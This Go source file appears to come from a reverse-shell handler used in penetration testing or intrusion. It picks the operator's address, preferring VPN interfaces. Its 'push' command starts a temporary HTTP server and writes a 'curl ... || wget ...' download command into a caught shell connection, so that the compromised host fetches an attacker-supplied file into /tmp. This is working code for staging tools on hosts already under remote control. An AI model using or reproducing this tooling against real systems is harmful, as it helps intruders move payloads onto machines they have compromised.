package main

import (
	"fmt"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"time"
)

func localIP() string {
	ifs, _ := net.Interfaces()
	prefer := map[string]bool{"tun0": true, "tap0": true, "wg0": true}
	var fallback string
	for _, ifc := range ifs {
		if ifc.Flags&net.FlagUp == 0 || ifc.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, _ := ifc.Addrs()
		for _, a := range addrs {
			var ip net.IP
			switch v := a.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}
			if ip == nil || ip.To4() == nil {
				continue
			}
			if prefer[ifc.Name] {
				return ip.String()
			}
			if fallback == "" {
				fallback = ip.String()
			}
		}
	}
	return fallback
}

func cmdPush(args []string) {
	if len(args) < 2 {
		warn("usage: push shN <local_file> [remote_path]")
		return
	}
	s := findShell(atoiSh(args[0]))
	if s == nil {
		warn("no such shell: %s", args[0])
		return
	}
	local := args[1]
	if _, err := os.Stat(local); err != nil {
		errp("push: %v", err)
		return
	}
	name := filepath.Base(local)
	remote := "/tmp/" + name
	if len(args) >= 3 {
		remote = args[2]
	}
	ip := localIP()
	if ip == "" {
		errp("push: no local IP found")
		return
	}
	ln, err := net.Listen("tcp", ":0")
	if err != nil {
		errp("push: %v", err)
		return
	}
	port := ln.Addr().(*net.TCPAddr).Port
	srv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.ServeFile(w, r, local)
	})}
	go srv.Serve(ln)
	info("push: serving http://%s:%d/%s -> %s (10m)", ip, port, name, remote)
	url := fmt.Sprintf("http://%s:%d/%s", ip, port, name)
	cmd := fmt.Sprintf("curl -s %s -o %s || wget -q %s -O %s\n", url, remote, url, remote)
	s.mu.Lock()
	s.conn.Write([]byte(cmd))
	s.mu.Unlock()

	go func() {
		time.Sleep(10 * time.Minute)
		srv.Close()
	}()
}
